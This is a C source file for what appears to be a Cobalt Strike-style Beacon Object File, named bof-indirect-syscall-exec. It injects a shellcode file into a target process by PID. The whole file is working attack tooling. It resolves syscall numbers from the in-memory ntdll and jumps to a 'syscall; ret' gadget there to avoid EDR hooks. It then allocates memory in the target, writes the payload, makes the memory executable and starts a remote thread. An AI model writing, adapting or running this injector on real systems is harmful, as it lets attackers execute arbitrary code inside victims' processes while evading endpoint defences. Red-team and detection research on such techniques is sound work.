/*
 * bof-indirect-syscall-exec <pid> <shellcode-file>
 *
 * Remote shellcode injection using indirect syscalls.  The syscall numbers
 * are resolved at runtime from the in-memory ntdll export table (Halo's Gate
 * / Tartarus Gate neighbor fallback), and each call jumps to a `syscall; ret`
 * gadget inside ntdll instead of entering the Nt* export prologues where
 * userland EDR hooks live.
 *
 * Flow: NtOpenProcess -> NtAllocateVirtualMemory(PAGE_READWRITE) ->
 *       NtWriteVirtualMemory -> NtProtectVirtualMemory(PAGE_EXECUTE_READ) ->
 *       NtCreateThreadEx -> NtClose.
 *
 * No RWX mapping is created and CreateRemoteThread is not used.  The target
 * process still needs a handle with VM/thread creation rights.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "syscallhelp.h"

typedef struct _BOF_OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PVOID ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} BOF_OBJECT_ATTRIBUTES;

typedef struct _BOF_CLIENT_ID {
    HANDLE UniqueProcess;
    HANDLE UniqueThread;
} BOF_CLIENT_ID;

typedef NTSTATUS (NTAPI *PFN_NtOpenProcess)(PHANDLE, ACCESS_MASK,
                                            BOF_OBJECT_ATTRIBUTES *,
                                            BOF_CLIENT_ID *);
typedef NTSTATUS (NTAPI *PFN_NtAllocateVirtualMemory)(HANDLE, PVOID *,
                                                      ULONG_PTR, PSIZE_T,
                                                      ULONG, ULONG);
typedef NTSTATUS (NTAPI *PFN_NtWriteVirtualMemory)(HANDLE, PVOID, PVOID,
                                                   SIZE_T, PSIZE_T);
typedef NTSTATUS (NTAPI *PFN_NtProtectVirtualMemory)(HANDLE, PVOID *,
                                                     PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *PFN_NtFreeVirtualMemory)(HANDLE, PVOID *, PSIZE_T,
                                                  ULONG);
typedef NTSTATUS (NTAPI *PFN_NtCreateThreadEx)(PHANDLE, ACCESS_MASK, PVOID,
                                               HANDLE, PVOID, PVOID, ULONG,
                                               SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *PFN_NtClose)(HANDLE);

enum {
    ISC_OPEN_PROCESS = 0,
    ISC_ALLOC_VM,
    ISC_WRITE_VM,
    ISC_PROTECT_VM,
    ISC_FREE_VM,
    ISC_CREATE_THREAD,
    ISC_CLOSE,
    ISC_COUNT
};

static NTSTATUS resolve_one(const BOF_MEM_PE *pe, const char *name,
                            DWORD *ssn, void **fn_out)
{
    void *fn = bof_mempe_export(pe, name, NULL);
    BOF_SSN_INFO info;

    if (!fn) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ntdll export not found: %s\n", name);
        return (NTSTATUS)0xC0000138L;
    }
    if (bof_mempe_resolve_ssn(pe, fn, &info) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "[-] cannot resolve syscall number: %s\n",
                     name);
        return (NTSTATUS)0xC0000002L;
    }
    *ssn = info.ssn;
    if (fn_out) *fn_out = fn;
    return 0;
}

void go(char *args, int alen)
{
    datap parser;
    int pid;
    char *path;
    int plen = 0;
    unsigned char *sc = NULL;
    unsigned int sclen = 0;
    HMODULE ntdll;
    BOF_MEM_PE pe;
    void *gadget;
    const char *names[ISC_COUNT] = {
        "NtOpenProcess", "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory", "NtFreeVirtualMemory",
        "NtCreateThreadEx", "NtClose"
    };
    DWORD ssn[ISC_COUNT];
    unsigned char *page = NULL;
    DWORD old = 0;
    HANDLE hp = NULL, ht = NULL;
    NTSTATUS st = 0;
    PVOID remote = NULL;
    SIZE_T rsize, wrote = 0;
    ULONG oldprot = 0;
    BOF_OBJECT_ATTRIBUTES oa;
    BOF_CLIENT_ID cid;
    int i;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    path = BeaconDataExtract(&parser, &plen);
    if (pid <= 0 || !path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: indirect-syscall-exec <pid> <shellcode-file>\n");
        return;
    }

    if (bof_read_file(path, &sc, &sclen) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (sclen < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n",
                     sclen);
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
    if (!ntdll || bof_mempe_init(&pe, ntdll) != 0) {
        bof_error_win32("GetModuleHandle(ntdll.dll)", KERNEL32$GetLastError(),
                        "cannot parse the in-memory ntdll image");
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    gadget = bof_mempe_find_syscall_gadget(&pe);
    if (!gadget) {
        bof_error_text("syscall gadget",
                       "no `syscall; ret` sequence found in ntdll");
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }

    for (i = 0; i < ISC_COUNT; i++) {
        st = resolve_one(&pe, names[i], &ssn[i], NULL);
        if (st < 0) {
            KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
            return;
        }
    }

    page = (unsigned char *)KERNEL32$VirtualAlloc(NULL, 0x1000,
                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) {
        bof_error_win32("VirtualAlloc(thunks)", KERNEL32$GetLastError(),
                        "cannot allocate the syscall thunk page");
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    for (i = 0; i < ISC_COUNT; i++)
        bof_indirect_thunk(page + (SIZE_T)i * 32, ssn[i], gadget);
    if (!KERNEL32$VirtualProtect(page, 0x1000, PAGE_EXECUTE_READ, &old)) {
        bof_error_win32("VirtualProtect(thunks)", KERNEL32$GetLastError(),
                        "cannot make the syscall thunks executable");
        KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
        KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
        return;
    }
    (void)KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(),
                                         page, 0x1000);

    bof_memzero(&oa, sizeof(oa));
    oa.Length = sizeof(oa);
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    cid.UniqueThread = NULL;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ Indirect syscall injection ================\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] ntdll=%p syscall;ret=%p payload=%u byte(s)\n",
                 ntdll, gadget, sclen);

    st = ((PFN_NtOpenProcess)(void *)(page + ISC_OPEN_PROCESS * 32))
            (&hp, PROCESS_ALL_ACCESS, &oa, &cid);
    if (st < 0 || !hp) {
        bof_error_ntstatus("NtOpenProcess (indirect)", st,
                           "cannot open the target process");
        bof_error_num("pid", (unsigned long long)pid);
        goto done;
    }

    rsize = (SIZE_T)sclen;
    st = ((PFN_NtAllocateVirtualMemory)(void *)(page + ISC_ALLOC_VM * 32))
            (hp, &remote, 0, &rsize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st < 0 || !remote) {
        bof_error_ntstatus("NtAllocateVirtualMemory (indirect)", st,
                           "cannot allocate RW memory in the target");
        bof_error_num("pid", (unsigned long long)pid);
        remote = NULL;
        goto done;
    }

    st = ((PFN_NtWriteVirtualMemory)(void *)(page + ISC_WRITE_VM * 32))
            (hp, remote, sc, (SIZE_T)sclen, &wrote);
    if (st < 0 || wrote != (SIZE_T)sclen) {
        bof_error_ntstatus("NtWriteVirtualMemory (indirect)", st,
                           "cannot write the shellcode into the target");
        bof_error_num("remote", (unsigned long long)(ULONG_PTR)remote);
        goto done;
    }

    st = ((PFN_NtProtectVirtualMemory)(void *)(page + ISC_PROTECT_VM * 32))
            (hp, &remote, &rsize, PAGE_EXECUTE_READ, &oldprot);
    if (st < 0) {
        bof_error_ntstatus("NtProtectVirtualMemory (indirect)", st,
                           "cannot switch the target buffer to RX");
        bof_error_num("remote", (unsigned long long)(ULONG_PTR)remote);
        goto done;
    }

    st = ((PFN_NtCreateThreadEx)(void *)(page + ISC_CREATE_THREAD * 32))
            (&ht, THREAD_ALL_ACCESS, NULL, hp, remote, NULL, 0,
             0, 0, 0, NULL);
    if (st < 0 || !ht) {
        bof_error_ntstatus("NtCreateThreadEx (indirect)", st,
                           "cannot create the remote thread");
        bof_error_num("pid", (unsigned long long)pid);
        bof_error_num("remote", (unsigned long long)(ULONG_PTR)remote);
        goto done;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] %u byte(s) written to PID %d at 0x%p (RW -> RX)\n",
                 sclen, pid, remote);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] remote thread started through indirect NtCreateThreadEx\n");
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] syscalls issued via ntdll syscall gadget 0x%p\n", gadget);

done:
    if (ht) ((PFN_NtClose)(void *)(page + ISC_CLOSE * 32))(ht);
    if (hp) {
        if (st < 0 && remote) {
            SIZE_T fsize = 0;
            (void)((PFN_NtFreeVirtualMemory)(void *)(page + ISC_FREE_VM * 32))
                    (hp, &remote, &fsize, MEM_RELEASE);
        }
        ((PFN_NtClose)(void *)(page + ISC_CLOSE * 32))(hp);
    }
    KERNEL32$VirtualFree(page, 0, MEM_RELEASE);
    KERNEL32$VirtualFree(sc, 0, MEM_RELEASE);
}
